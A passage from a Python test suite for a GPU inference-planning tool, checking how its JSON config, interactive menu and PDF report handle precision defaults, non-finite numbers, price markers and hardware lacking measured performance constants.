    assert README_JSON_DEFAULT in readme, "README.md does not state a JSON config's default precision"

test("a JSON config that names a preset and no precision plans what the command line plans for it",
     check_a_json_preset_without_a_precision_plans_what_the_cli_plans)


# Every other setting a JSON config can carry, each at a value that isn't its default. An
# attention mode comes with the parameter it needs.
JSON_OTHER_SETTINGS = {
    "params": 9, "active": 50, "layers": 40, "kv_heads": 4, "h_dim": 64, "shared_exp": 1,
    "attn": {"attn": "mla", "mla_dim": 576}, "mla_dim": 576,
    "swa_win": {"attn": "swa", "swa_win": 4096, "swa_local": 16}, "swa_local": 16,
    "max_ctx": 65536, "shared_prefix": 512, "prefix_caching": True,
    "ctx": 32768, "conc": 16, "n_gpu": 4, "nvlink": False, "kv_bpp": 1,
    "hf_model": "/opt/models/mine", "model_name": "Mine", "not_a_field": 1,
}


def check_no_other_setting_turns_a_json_presets_default_off():
    """The default was tried with a preset, a card and little else, so one that gave way to
    a context length, a concurrency, NVLink off, a model name or an overridden size passed.
    Every setting a config can carry, from the planner's own lists, alone and all at once,
    on a card that runs FP8 and one that can't. So did one that wanted "gpu" present and
    known, that took only spaces for a blank, that read "bpp": null as no width, and that
    gave FP8 to an AMD card the ROCm table doesn't know."""
    want_keys = (set(gr.ARCH_TYPES) | gr.REQUEST_KEYS) - {"preset", "gpu", "bpp", "quant"} | {"model_name", "not_a_field"}
    assert set(JSON_OTHER_SETTINGS) == want_keys, sorted(set(JSON_OTHER_SETTINGS) ^ want_keys)
    settings = {k: v if isinstance(v, dict) else {k: v} for k, v in JSON_OTHER_SETTINGS.items()}
    settings["all at once"] = {k: v for part in settings.values() for k, v in part.items()}
    probe = "__unknown_target_probe"
    with tempfile.TemporaryDirectory() as d:
        config = os.path.join(d, "c.json")
        for slug, want in (("h100-80", (1, "fp8")), ("mi210-64", (2, ""))):
            for name, extra in settings.items():
                got = json_config_outcome(config, dict({"preset": "llama31-8b", "gpu": slug}, **extra))
                assert got == want, (slug, name, got)
            for blank in ("\t", "\n", " \r\n "):
                got = json_config_outcome(config, {"preset": "llama31-8b", "gpu": slug, "quant": blank})
                assert got == want, (slug, blank, got)
        assert not gr.fp8_weights_blocked(gr.GPUS[gr.DEFAULT_GPU_KEY]), "the default card's default is FP8"
        for raw in ({"preset": "llama31-8b"}, {"preset": "llama31-8b", "gpu": "no-such-card"}):
            assert json_config_outcome(config, raw) == (1, "fp8"), (raw, json_config_outcome(config, raw))
        try:
            got = json_config_outcome(config, {"preset": "llama31-8b", "gpu": "h100-80", "bpp": None})
        except TypeError as e:
            assert "cfg['bpp']" in str(e), str(e)
        else:
            raise AssertionError(f'"bpp": null was planned as {got}')
        gr.GPUS[probe] = dict(gr.GPUS["mi300x-192"], name="Unknown-target card", gfx="gfx000")
        try:
            assert json_config_outcome(config, {"preset": "llama31-8b", "gpu": probe}) == (2, "")
        finally:
            del gr.GPUS[probe]

test("no other setting in a JSON config turns a preset's default precision off",
     check_no_other_setting_turns_a_json_presets_default_off)


def pdf_page_text(path):
    """The text a PDF this tool wrote draws: its compressed streams, unpacked. No PDF
    reader is needed to run the suite."""
    with open(path, "rb") as f:
        streams = re.findall(rb"stream\r?\n(.*?)~>\s*endstream", f.read(), re.S)
    text = b"\n".join(zlib.decompress(base64.a85decode(b"".join(s.split()))) for s in streams)
    return text.decode("latin-1")


def check_the_json_command_line_plans_the_default():
    """The script itself, run with --json on a card that runs FP8 and one that can't: the
    command its PDF prints. Only from_json() was asked, so an entry point that changed its
    answer passed."""
    with tempfile.TemporaryDirectory() as d:
        for slug, fp8 in (("h100-80", True), ("mi210-64", False)):
            config, out = os.path.join(d, f"{slug}.json"), os.path.join(d, f"{slug}.pdf")
            with open(config, "w") as f:
                json.dump({"preset": "llama31-8b", "gpu": slug}, f)
            run = subprocess.run([sys.executable, os.path.join(ROOT, "generate_report.py"), "--json", config, "-o", out],
                                 capture_output=True, text=True)
            assert run.returncode == 0, (slug, run.stderr[-300:])
            text = pdf_page_text(out)
            assert "--max-model-len" in text, f"{slug}: no command was read out of the PDF"
            assert ("--quantization fp8" in text) == fp8 and ("--quantization" in text) == fp8, slug

test("--json on the command line plans a preset's default precision",
     check_the_json_command_line_plans_the_default)


def check_the_cli_refuses_a_json_width_with_exit_2():
    """The command line itself, for a JSON config the width rules refuse: the reason on
    stderr, exit status 2, and no PDF. Only --preset had been driven to a refusal, so a
    --json refusal on stdout with exit 1 passed."""
    with tempfile.TemporaryDirectory() as d:
        config, out = os.path.join(d, "c.json"), os.path.join(d, "r.pdf")
        with open(config, "w") as f:
            json.dump({"preset": "llama31-8b", "gpu": "h100-80", "quant": "gguf"}, f)
        run = subprocess.run([sys.executable, os.path.join(ROOT, "generate_report.py"), "--json", config, "-o", out],
                             capture_output=True, text=True)
        assert run.returncode == 2, (run.returncode, run.stderr[-300:])
        assert f"error: {json_precision('gguf', None, 'nvidia')}" in run.stderr, run.stderr[-400:]
        assert not os.path.exists(out), "a PDF was written for a refused plan"

test("the CLI refuses a JSON config's width with the reason and exit status 2, and writes no PDF",
     check_the_cli_refuses_a_json_width_with_exit_2)


# JSON's non-finite literals as Python's json reads them, and a number too large for a
# float, which it reads as Infinity: each with what the refusal shows.
NON_FINITE_JSON = {"NaN": "NaN", "Infinity": "Infinity", "-Infinity": "-Infinity", "1e400": "Infinity",
                   "-1e400": "-Infinity"}


def non_finite_refusal(label, shown):
    return f"{label}: {shown} isn't a finite number, so the plan can't be sized from it. Give a number."


def check_a_non_finite_json_number_is_refused_by_name():
    """A JSON config's NaN or Infinity crashed the sizing with a traceback (bpp beside
    gguf, ctx, conc, n_gpu, kv_bpp), and as "nvlink" planned NVLink. Every key a config
    can carry, and one the planner has never heard of, given each non-finite literal
    through both of from_json()'s branches, with the cards rotating, is refused naming
    the key."""
    keys = sorted(set(gr.ARCH_TYPES) | gr.REQUEST_KEYS | {"not_a_field"})
    cards = list(gr.GPUS)
    bases = {"preset": {"preset": "llama31-8b"}, "raw": gr.arch_fields(gr.PRESETS["llama31-8b"])}
    with tempfile.TemporaryDirectory() as d:
        config = os.path.join(d, "c.json")
        for k, key in enumerate(keys):
            for branch, base in bases.items():
                for literal, shown in NON_FINITE_JSON.items():
                    raw = dict(base, gpu=cards[k % len(cards)])
                    raw[key] = "@NUMBER@"
                    with open(config, "w") as f:
                        f.write(json.dumps(raw).replace('"@NUMBER@"', literal))
                    try:
                        gr.from_json(config)
                        got = None
                    except gr.PlanRefused as refused:
                        got = str(refused)
                    assert got == non_finite_refusal(json.dumps(key), shown), (key, branch, literal, got)

test("a JSON config's NaN or Infinity is refused, naming its key, on every key and both branches",
     check_a_non_finite_json_number_is_refused_by_name)


def check_the_menu_refuses_a_non_finite_number_when_it_is_typed():
    """The menu's two float answers, the parameter count and the MoE active share, took
    "nan" and "inf" and crashed the sizing. Each spelling float() reads as NaN or
    Infinity, typed at either, is refused before the model id is asked for."""
    rest = ["/opt/models/m", "", str(list(gr.GPUS).index("h100-80") + 1), "1", "", "n", "8192", "1"]
    for at, label in ((1, "Parameters (B)"), (2, "MoE active %")):
        for typed in ("nan", "NaN", "inf", "-inf", "Infinity", "1e400"):
            custom = ["custom", "8", "100", "32", "8", "128", "0"]
            custom[at] = typed
            answers = unittest.mock.Mock(side_effect=custom + rest)
            try:
                with unittest.mock.patch("builtins.input", answers), contextlib.redirect_stdout(io.StringIO()):
                    gr.interactive_mode()
                got = None
            except gr.PlanRefused as refused:
                got = str(refused)
            assert got == non_finite_refusal(label, json.dumps(float(typed))), (label, typed, got)
            assert answers.call_count == len(custom), f"{label} {typed!r}: refused after {answers.call_count} answers"

test("the interactive menu refuses a NaN or Infinity as soon as it is typed",
     check_the_menu_refuses_a_non_finite_number_when_it_is_typed)


def check_the_cli_refuses_a_non_finite_json_number_with_exit_2():
    """The command line itself, with the cold check's own reproduction: GGUF on an AMD
    card at "bpp": NaN, which ended in a ValueError traceback and exit 1. The reason on
    stderr, exit status 2, no PDF."""
    slug = next(s for s, row in gr.GPUS.items() if row["vendor"] == "amd")
    with tempfile.TemporaryDirectory() as d:
        config, out = os.path.join(d, "c.json"), os.path.join(d, "r.pdf")
        with open(config, "w") as f:
            f.write(json.dumps({"preset": "llama31-8b", "gpu": slug, "quant": "gguf", "bpp": "@"}).replace('"@"', "NaN"))
        run = subprocess.run([sys.executable, os.path.join(ROOT, "generate_report.py"), "--json", config, "-o", out],
                             capture_output=True, text=True)
        assert run.returncode == 2, (run.returncode, run.stderr[-300:])
        assert f"error: {non_finite_refusal(json.dumps('bpp'), 'NaN')}" in run.stderr, run.stderr[-400:]
        assert not os.path.exists(out), "a PDF was written for a refused plan"

test("the CLI refuses a JSON config's NaN with the reason and exit status 2, and writes no PDF",
     check_the_cli_refuses_a_non_finite_json_number_with_exit_2)


test("the PDF cost table's tier names carry no provider parenthetical",
     check_pdf_tier_names_are_bare)


MENU_PRICE_RE = re.compile(r"\$[\d.]+(\*?)-\$[\d.]+(\*?)/hr")


def check_interactive_gpu_menu_marks_sourced_prices():
    """Cold-check finding (minor): the interactive CLI's GPU menu named
    neither state, for either price shown, unlike every other surface. A
    full "Provider · SKU · region · read date" per row does not fit a
    numbered list of a dozen cards, so this checks the compact marker
    instead: every GPU with a recorded spot/hyper source gets a '*' on that
    specific price, every GPU without does not — checked separately per
    price, and read off the real catalog rather than a hand-picked pair,
    so an unusual future catalog (sourced spot but not hyper, say) is
    still checked correctly instead of by a rule that happens to work for
    today's rows alone."""
    # interactive_mode() asks more questions than this test cares about
    # (preset, precision, KV cache, ...); only the GPU menu it prints before
    # the first answer is read matters here, and abandoning the script part
    # way through raises once input() runs dry — expected, not a failure.
    with unittest.mock.patch("builtins.input", side_effect=["1", "1"]), \
         contextlib.redirect_stdout(io.StringIO()) as out:
        try:
            gr.interactive_mode()
        except StopIteration:
            pass
    printed = out.getvalue()
    menu_lines = {}
    for line in printed.splitlines():
        m = re.match(r"^\s*(\d+)\.\s", line)
        if m:
            menu_lines[m.group(1)] = line
    checked = 0
    for i, (k, v) in enumerate(gr.GPUS.items()):
        line = menu_lines.get(str(i + 1))
        assert line and k in line, f"{k}: not found on its own numbered menu line: {line!r}"
        # Either kind of named, dated source earns the mark.
        ps = {**(v.get("priceRecord") or {}), **(v.get("priceSource") or {})}
        checked += 1
        if v["spot"] is None or v["hyper"] is None:
            # A card with a null end shows the tiers it does price, cheapest tier
            # first, each marked the same way, or the null wording — never "$None".
            priced = [(t, v[t]) for t in ("spot", "spec", "hyper") if v[t] is not None]
            want = ("-".join(f"${p}{'*' if t in ps else ''}" for t, p in priced) + "/hr"
                    if priced else "no confirmed hourly price")
            assert line.endswith(f", {want})"), f"{k}: menu line should end ', {want})': {line!r}"
            continue
        price_m = MENU_PRICE_RE.search(line)
        assert price_m, f"{k}: menu line does not carry a $spot-$hyper/hr figure: {line!r}"
        spot_starred, hyper_starred = bool(price_m.group(1)), bool(price_m.group(2))
        assert spot_starred == ("spot" in ps), (
            f"{k}: spot price starred={spot_starred}, but priceSource carries spot={('spot' in ps)}: {line!r}")
        assert hyper_starred == ("hyper" in ps), (
            f"{k}: hyper price starred={hyper_starred}, but priceSource carries hyper={('hyper' in ps)}: {line!r}")
    assert checked == len(gr.GPUS), f"only checked {checked} of {len(gr.GPUS)} catalog rows"

test("the interactive CLI's GPU menu marks a price with a recorded source, per price",
     check_interactive_gpu_menu_marks_sourced_prices)


# ---- hardware with no measured constants ------------------------------------
# The ruling: a card whose perfKey has no PERF entry gets its full VRAM breakdown,
# fit verdict, cost and command, and no throughput. Every figure that needs a
# constant is None and the report says why in their place. The fallback to
# nvidia is what this replaces. Each probe is a pair — the same cfg on a card
# with constants and on the same card without — so every assertion below is
# about the constants and nothing else.
print("\nHardware with no measured constants")

# Every field compute() returns that reads no PERF constant: the ruling, written
# down. Everything else it returns has to be None without constants, so a
# throughput figure added later that forgets to suppress fails the first test
# below, and so does a new VRAM figure, until someone decides its side.
SURVIVE_WITHOUT_CONSTANTS = {
    # VRAM, capacity and the fit they decide
    "weights_gb", "kv_gb", "act_gb", "total_oh", "total_gb", "per_w", "per_kv", "per_a",
    # the two overhead allowances the notes print, which read no PERF constant
    "context_gb_per_device", "peer_buffer_gb",
    "per_oh", "per_total", "total_vram", "free_kv", "kv_per_tok_gb", "kv_bytes_per_tok",
    "max_ctx_1", "max_conc_8k", "max_conc_4k", "kv_saved_by_prefix_gb", "eff_prefix",
    "is_moe", "total_tokens", "device_count", "device_gb", "device_bw", "fits", "comfortable",
    # the parallelism split
    "tp", "dp", "shard_divisor", "model_copies",
    # batch sizes, which are KV arithmetic
    "eff_batch", "max_batch_kv", "batch_limited", "sat_batch",
    # cost
    "hourly_hyper", "hourly_spec", "hourly_spot",
    # a fact about the card and the precision rather than a constant
    "fp8_no_tensor_cores",
}
# The fields the ruling names, so the set above cannot absorb one of them.
NAMED_SUPPRESSED = {"single_tok", "agg_tok", "sat_tok", "per_user_load", "agg_obs_lo",
                    "agg_obs_hi", "ttft_ms", "ttft_cold_ms", "ttft_warm_ms", "compute_ratio",
                    "perf_mbu", "perf_mfu_decode", "perf_mfu_prefill", "perf_obs_lo",
                    "perf_obs_hi", "perf_fp8_ratio"}


# Every row in the catalog is a single-device board, and the AMD rows to come
# mostly will be, so a grid built on the dual-GCD fixture alone would never
# render the shape the tool actually ships. generate() could print an estimate,
# or withhold a row, on `devices == 1` — or on the KV dtype, or on an attention
# mode, or on a preset having named the model — and nothing here would look. So
# the grid runs real catalog rows beside the fixture and rotates what the
# document can branch on.
PROBE_CARDS = [
    ("H100 80GB (FP8 cores)", gr.GPUS["h100-80"]),
    ("A100 80GB (no FP8 cores)", gr.GPUS["a100-80"]),
    ("RTX 4090 (consumer, PCIe)", gr.GPUS["rtx4090-24"]),
    ("T4 16GB (no FP8 cores)", gr.GPUS["t4-16"]),
    ("B200 192GB", gr.GPUS["b200-192"]),
    ("dual-GCD board (2 devices)", DUAL),
    # Two cards whose vendor is not nvidia, under names no catalog row has, so a
    # report branching on the vendor — or on a name it has never seen — is probed
    # apart from the real rows below. Their perfKey is one PERF has, because a
    # probe is a pair and the constants are what the pair varies: fixing the key
    # isolates the vendor.
    ("MI355X 288GB (amd, oam, not in the catalog)",
     dict(gr.GPUS["b200-192"], name="MI355X 288 GB", vendor="amd", form="oam")),
    ("Radeon PRO W7900 (amd, workstation)",
     dict(gr.GPUS["rtx6000ada-48"], name="Radeon PRO W7900 48 GB", vendor="amd")),
] + [
    # And every real row whose vendor is not nvidia, derived from the catalog so
    # a row added later joins the grid: their real names, forms, device counts
    # and unpriced tiers, given a key PERF has for the side with constants.
    (f"{g['name']} (catalog, {g['vendor']}, {g['form']})", dict(g, perfKey="nvidia"))
    for g in gr.GPUS.values() if g["vendor"] != "nvidia"
]
PROBE_PRESETS = [("8B dense", "llama31-8b"), ("70B dense", "llama31-70b"),
                 ("30B MoE", "qwen3-30b"), ("26B SWA", "gemma4-26b"), ("671B MLA", "dsr1-671b")]
PROBE_PRECISIONS = [("bf16", {"bpp": 2}), ("fp8", {"bpp": 1, "quant": "fp8"}),
                    ("awq", {"bpp": 0.5, "quant": "awq"}),
                    # Both of the other quantisations the tool offers. GGUF is a
                    # branch the command builder already takes, so it is a branch
                    # a leak can ride.
                    ("gptq", {"bpp": 0.5, "quant": "gptq"}),
                    ("gguf Q4_K_M", {"bpp": 0.63, "quant": "gguf"})]
PROBE_LOADS = [
    ("16 at 8K", {"ctx": 8192, "conc": 16}),
    ("256 at 1K", {"ctx": 1024, "conc": 256}),
    ("4 at 32K behind an 8K prefix",
     {"ctx": 32768, "conc": 4, "shared_prefix": 8192, "prefix_caching": True}),
    # A prefix configured and the caching switched off, which the grid never
    # took: every load that named a prefix also enabled caching for it.
    ("4 at 32K, 8K prefix, caching off",
     {"ctx": 32768, "conc": 4, "shared_prefix": 8192, "prefix_caching": False}),
]
# More than one key with no PERF entry, because a leak can be gated on the key
# itself rather than on its absence. Every key a catalog row names that PERF has
# no entry for — the AMD architectures — derived rather than typed, plus a
# placeholder no row will ever name.
PROBE_UNKNOWN_KEYS = ["no-such-key"] + sorted({g["perfKey"] for g in gr.GPUS.values()
                                                if g["perfKey"] not in gr.PERF})
assert len(PROBE_UNKNOWN_KEYS) >= 2, "no catalog row names a key PERF lacks, so only the placeholder is probed"
CATALOG_NAMES = {g["name"] for g in gr.GPUS.values()}


def absent_pairs():
    """(label, cfg with constants, the same cfg without), over the axes above:
    one device and two per board, one board to past an NVLink domain and past a
    data-parallel split, dense / MoE / SWA / MLA, three weight precisions, both
    KV dtypes, both interconnects, three loads including a shared prefix and a
    saturated short context on the compute ceiling, cards with and without FP8
    tensor cores, and a model the preset named against one it did not."""
    pairs = []
    i = 0
    for card_name, card in PROBE_CARDS:
        # Counts that are not powers of two, that sit on an NVLink domain
        # boundary, and that sit past one with an uneven split.
        for boards in (1, 2, 3, 5, 8, 12, 16):
            model_name, preset = PROBE_PRESETS[i % len(PROBE_PRESETS)]
            prec_name, prec = PROBE_PRECISIONS[(i // 2) % len(PROBE_PRECISIONS)]
            load_name, load = PROBE_LOADS[(i // 4) % len(PROBE_LOADS)]
            kv_bpp = 1 if i % 2 else 2
            nvlink = i % 3 != 0
            named = i % 4 == 1
            # The report's other naming path: a model imported by HuggingFace id
            # rather than chosen from the presets. Exclusive with `named`.
            imported = i % 4 == 3
            # Decorrelated from the KV dtype, so "this key" and "FP8 KV" are not
            # the same probe.
            unknown_key = PROBE_UNKNOWN_KEYS[(i // 8) % len(PROBE_UNKNOWN_KEYS)]
            unknown_card = dict(card, perfKey=unknown_key)
            base = dict(gr.arch_fields(gr.PRESETS[preset]), bpp=2, ctx=8192, conc=16,
                        n_gpu=boards, nvlink=nvlink, kv_bpp=kv_bpp,
                        # Both come from a preset or from the raw defaults every
                        # builder falls back to; a hand-built cfg with neither is
                        # not a state the tool can reach.
                        hf_model=gr.PRESETS[preset]["hf"] if named
                        else "org/imported-27b" if imported else "/opt/models/YourModel",
                        model_name=gr.PRESETS[preset]["name"] if named
                        else "org/imported-27b" if imported
                        else f"{gr.arch_fields(gr.PRESETS[preset])['params']}B model")
            base.update(prec)
            base.update(load)
            pairs.append((
                f"{card_name} x{boards}, {model_name}, {prec_name}, {load_name}, "
                f"KV {'FP8' if kv_bpp < 2 else 'BF16'}, {'NVLink' if nvlink else 'PCIe'}"
                f"{', preset named' if named else ''}{', model imported' if imported else ''}"
                f', unknown key "{unknown_key}"',
                dict(base, gpu=card, vendor=card["vendor"], perfKey=card["perfKey"]),
                dict(base, gpu=unknown_card, vendor=unknown_card["vendor"],
                     perfKey=unknown_card["perfKey"])))
            i += 1
    return pairs


def check_without_constants_only_the_figures_that_need_them_go():
    over = bound = False
    # Every axis the grid claims to cover, counted while it runs. A grid that
    # quietly stops rendering single-device boards, or FP8 KV, or MLA, says
    # nothing about those shapes, and the tests below would still be green — so
    # the claim is checked rather than written in a docstring.
    axes = {"a single-device board": 0, "two devices on one board": 0, "one board": 0,
            "a board count that is not a power of two": 0, "a full NVLink domain": 0,
            "past an NVLink domain": 0, "a data-parallel split": 0, "FP8 KV cache": 0,
            "BF16 KV cache": 0, "NVLink": 0, "PCIe": 0, "sliding-window attention": 0,
            "MLA": 0, "a mixture of experts": 0, "FP8 on silicon without FP8 cores": 0,
            "a model the preset named": 0, "a model imported by id": 0,
            "a model neither named nor imported": 0, "a shared prefix with caching on": 0,
            "a shared prefix with caching off": 0, "a vendor that is not nvidia": 0,
            "a card name unlike the catalog's": 0, "the placeholder unknown key": 0,
            "an unknown key that is not the placeholder": 0, "GGUF weights": 0,
            "GPTQ weights": 0, "AWQ weights": 0, "FP8 weights": 0, "unquantised weights": 0}
    for label, kcfg, ucfg in absent_pairs():
        known, unknown = gr.compute(kcfg), gr.compute(ucfg)
        devices = kcfg["gpu"].get("devices", 1) or 1
        axes["a single-device board"] += devices == 1
        axes["two devices on one board"] += devices > 1
        axes["one board"] += kcfg["n_gpu"] == 1
        axes["a board count that is not a power of two"] += kcfg["n_gpu"] not in (1, 2, 4, 8, 16)
        axes["a full NVLink domain"] += gr.device_count_for(kcfg) == 8
        axes["past an NVLink domain"] += gr.device_count_for(kcfg) > 8
        axes["a data-parallel split"] += known["dp"] > 1
        axes["FP8 KV cache"] += kcfg.get("kv_bpp", 2) < 2
        axes["BF16 KV cache"] += kcfg.get("kv_bpp", 2) == 2
        axes["NVLink"] += bool(kcfg.get("nvlink"))
        axes["PCIe"] += not kcfg.get("nvlink")
        axes["sliding-window attention"] += kcfg.get("attn") == "swa"
        axes["MLA"] += kcfg.get("attn") == "mla"
        axes["a mixture of experts"] += known["is_moe"]
        axes["FP8 on silicon without FP8 cores"] += bool(known.get("fp8_no_tensor_cores"))
        imported = kcfg["model_name"] == kcfg["hf_model"]
        named = not imported and kcfg["model_name"] != f"{kcfg['params']}B model"
        axes["a model the preset named"] += named
        axes["a model imported by id"] += imported
        axes["a model neither named nor imported"] += not named and not imported
        axes["a shared prefix with caching on"] += bool(kcfg.get("shared_prefix")) and bool(
            kcfg.get("prefix_caching"))
        axes["a shared prefix with caching off"] += bool(kcfg.get("shared_prefix")) and not bool(
            kcfg.get("prefix_caching"))
        axes["a vendor that is not nvidia"] += kcfg["gpu"]["vendor"] != "nvidia"
        axes["a card name unlike the catalog's"] += kcfg["gpu"]["name"] not in CATALOG_NAMES
        axes["the placeholder unknown key"] += ucfg["perfKey"] == "no-such-key"
        axes["an unknown key that is not the placeholder"] += ucfg["perfKey"] != "no-such-key"
        for q in ("gguf", "gptq", "awq", "fp8"):
            axes[f"{q.upper()} weights"] += kcfg.get("quant") == q
        axes["unquantised weights"] += not kcfg.get("quant")
        assert known["throughput_modelled"] is True, f"{label}: the card with constants is not modelled"
        assert unknown["throughput_modelled"] is False, f"{label}: a perfKey with no entry is modelled"
        assert set(known) == set(unknown), f"{label}: the two results carry different fields"
        suppressed = set(known) - SURVIVE_WITHOUT_CONSTANTS - {"throughput_modelled"}
        assert NAMED_SUPPRESSED <= suppressed, (
            f"listed as surviving, though the ruling suppresses them: {sorted(NAMED_SUPPRESSED - suppressed)}")
        for k in sorted(suppressed):
            # None exactly: 0 prints as "0 tokens/sec".
            assert unknown[k] is None, f"{label}: {k} is {unknown[k]!r} with no constants — it has to be None"
            assert known[k] is not None, f"{label}: {k} is None even with constants"
        for k in sorted(SURVIVE_WITHOUT_CONSTANTS):
            assert k in known, f"{k} is listed as surviving, but compute() returns no such field"
            assert unknown[k] == known[k] and type(unknown[k]) is type(known[k]), (
                f"{label}: {k} moved when the constants went: {known[k]!r} -> {unknown[k]!r}")
        assert gr.build_vllm_cmd(ucfg, unknown) == gr.build_vllm_cmd(kcfg, known), (
            f"{label}: the vLLM command depends on the constants")
        if not known["fits"]:
            over = True
            assert gr.boards_needed(ucfg, unknown) == gr.boards_needed(kcfg, known), (
                f"{label}: the board count depends on the constants")
            assert gr.boards_advice(ucfg, unknown) == gr.boards_advice(kcfg, known), (
                f"{label}: the advice depends on the constants")
        # compute() exports no compute-bound flag; a ceiling that holds the
        # saturated figure is one that more bandwidth does not move.
        faster = gr.compute(dict(kcfg, gpu=dict(kcfg["gpu"], bw=kcfg["gpu"]["bw"] * 10)))
        bound = bound or faster["sat_tok"] == known["sat_tok"]
    assert over, "every probe fits, so the board recommendation was never compared"
    assert bound, "no probe sits on the compute ceiling, so the decode MFU path was never suppressed"
    missing = sorted(k for k, n in axes.items() if not n)
    assert not missing, f"the probe grid no longer renders: {', '.join(missing)}"

test("with no constants, every figure that needs one is None and nothing else moves, command included",
     check_without_constants_only_the_figures_that_need_them_go)


def check_a_perf_key_with_no_entry_never_gets_nvidias_constants():
    cfg = gr.from_cli_args(cli_args_for("llama31-8b"))
    nvidia = gr.compute(cfg)
    assert nvidia["throughput_modelled"] is True, "the H100 probe must be modelled"
    # A typo, a case slip, a vendor name, dict-method names, and non-strings —
    # unhashable ones included, which a bare PERF.get() would raise on.
    for key in ("Nvidia", "NVIDIA", "nvidia ", " nvidia", "nvida", "amd", "cdna3", "",
                "constructor", "__proto__", "toString", "get", "keys",
                None, 0, 42, True, ["nvidia"], ("nvidia",), {"nvidia": 1}):
        try:
            got = gr.compute(dict(cfg, perfKey=key))
        except Exception as e:
            raise AssertionError(f"perfKey {key!r} raised {type(e).__name__}: {e}")
        assert got["throughput_modelled"] is False, f"perfKey {key!r} was treated as having constants"
        assert got["single_tok"] != nvidia["single_tok"], f"perfKey {key!r} was given NVIDIA's single_tok"
        for k in ("single_tok", "agg_tok", "ttft_ms", "perf_mbu", "perf_mfu_decode"):
            assert got[k] is None, f"perfKey {key!r}: {k} is {got[k]!r}"
    keyless = {k: v for k, v in cfg.items() if k != "perfKey"}
    assert gr.compute(keyless)["throughput_modelled"] is False, "a cfg with no perfKey was given constants"
    # The lookup reads perfKey, not vendor — the field it used to read.
    assert gr.compute(dict(cfg, vendor="nvidia", perfKey="no-such-key"))["throughput_modelled"] is False, (
        'vendor "nvidia" granted constants to a key with none')
    other = gr.compute(dict(cfg, vendor="acme", perfKey="nvidia"))
    assert other["throughput_modelled"] is True, 'vendor "acme" removed constants its perfKey has'
    assert other["single_tok"] == nvidia["single_tok"] and other["perf_mbu"] == gr.PERF["nvidia"]["mbu"]

test("a perfKey with no PERF entry gets no constants — never NVIDIA's, and never an exception",
     check_a_perf_key_with_no_entry_never_gets_nvidias_constants)


# A throughput or TTFT figure, however its unit is spelled: "tok/s", "t/s",
# "tokens/sec", "tokens per second", "per sec", "ms", "milliseconds" — the same
# pattern the page is read with in tests/model.test.js. The checks below do not
# lean on it alone: a figure under a unit nobody listed still prints a number and
# still shows text the report with constants does not, and both are checked on
# their own.
FIGURE = re.compile(r"\bt(?:ok(?:en)?s?)?\s*(?:/|per)\s*s(?:ec(?:ond)?s?)?\b|\bper\s+sec(?:ond)?s?\b"
                    r"|\btps\b|\d\s*ms\b|\bmilli-?seconds?\b", re.I)
NUMBER = re.compile(r"\d+(?:[.,]\d+)*")


def in_order_within(few, many):
    """Whether every item of `few` occurs in `many`, in the same order."""
    it = iter(many)
    return all(any(x == y for y in it) for x in few)


# What a reader takes in: reportlab's inline markup stripped, entities decoded,
# whitespace collapsed, the generation timestamp normalised so two renders a
# minute apart still compare, and the card's own name taken out — a name is the
# one place in a reason where a digit belongs. Attribute values are read rather
# than stripped with their tag: a link or a title is text a reader can reach.
TIMESTAMP = re.compile(r"Generated \w+ \d+, \d{4} at \d{2}:\d{2}")
ATTRIBUTE = re.compile(r'\s(?:href|title|alt)="([^"]*)"')


def texts_of(raw, name):
    t = TIMESTAMP.sub("Generated <ts>", str(raw))
    attrs = ATTRIBUTE.findall(t)
    t = re.sub(r"<[^>]*>", " ", t)
    for entity, ch in (("&nbsp;", " "), ("&lt;", "<"), ("&gt;", ">"), ("&amp;", "&")):
        t = t.replace(entity, ch)

    def flat(x):
        return re.sub(r"\s+", " ", x.replace(name, " ")).strip()

    return ([x for x in re.split(r"(?<=[.!?])\s+", flat(t)) if x]
            + [x for x in map(flat, attrs) if x])


def words_of(text):
    return re.findall(r"[a-z0-9]+", text.lower())


def with_moved_figures(c):
    """The same result with every figure that needs a constant moved — numbers
    scaled and offset, flags flipped — and everything the ruling lets survive
    untouched. A string that reads differently under it is a string that carries
    one of those figures, so no unit has to be recognised to find one."""
    return {k: (v if k == "throughput_modelled" or k in SURVIVE_WITHOUT_CONSTANTS
                else (not v) if isinstance(v, bool)
                else (v * 3 + 7) if isinstance(v, (int, float)) else v)
            for k, v in c.items()}


_ABSENT_VIEWS = []


def absent_views():
    """Rendered once and shared by the checks below: the report with constants,
    the same report with every figure that needs one moved, and the report
    without. (label, cfg with, cfg without, strings, moved strings, strings
    without.)"""
    if not _ABSENT_VIEWS:
        for label, kcfg, ucfg in absent_pairs():
            _ABSENT_VIEWS.append((label, kcfg, ucfg, story_strings(kcfg),
                                  story_strings(kcfg, with_moved_figures(gr.compute(kcfg))),
                                  story_strings(ucfg)))
    return _ABSENT_VIEWS


# The only text a report with no constants may show that the report with them
# does not: the reason, as the document words it, with the card's own name taken
# out. Reword one of these and this list moves with it — which is what makes the
# wording a contract rather than whatever generate() happens to say that day.
REASON = [
    # the section head, which is "Throughput estimate" when there is one
    "Throughput",
    # the throughput table, where the five figures and the Basis row were
    "Throughput and TTFT",
    "Not modelled",
    # the paragraph under it, sentence by sentence
    "No measured utilisation is published for : there are no memory-bandwidth or compute "
    "utilisation figures for this hardware.",
    "Estimating its throughput or time to first token would mean borrowing another "
    "architecture's constants, which do not transfer, so this report gives neither.",
    "The VRAM, fit, cost and command figures do not depend on them.",
    # the interconnect note, where the PCIe decode loss was
    "PCIe provides 64-128 GB/s.",
]

# The only sentence a report with no constants may show that is neither in the
# list above nor shown verbatim with them: a speed sentence with its speed clause
# taken off, exactly as generate() writes it. A literal, not "any subsequence of
# the words" — a subsequence can keep the number and drop only the words the
# speech patterns key on, which says more rather than less. It is still checked
# to be a shortening of a sentence that really stood in that report.
SHORTENED = [
    "Above one NVLink domain both the split and the interconnect factor priced against it are "
    "heuristics; nothing here is measured above 2 devices.",
    # The same sentence on an OAM board, whose domain is its Infinity Fabric.
    "Above one Infinity Fabric domain both the split and the interconnect factor priced against it "
    "are heuristics; nothing here is measured above 2 devices.",
]


def check_the_report_says_why_where_the_figures_were():
    """The PDF is the document that gets forwarded. Discovered like the page's
    surfaces: the strings that carry a throughput or TTFT figure for the card
    with constants must all be gone for the card without, and the reason must
    stand in the throughput section, once. Every sentence that talks about those
    figures, or about speed, goes with them. Everything before the section, and
    the cost and the command after it, reads exactly as it does with constants."""
    figure = FIGURE
    why = (re.compile(r"no measured utilisation", re.I), re.compile(r"do not\s+transfer", re.I))
    speech = {
        "single-stream": re.compile(r"single-stream", re.I),
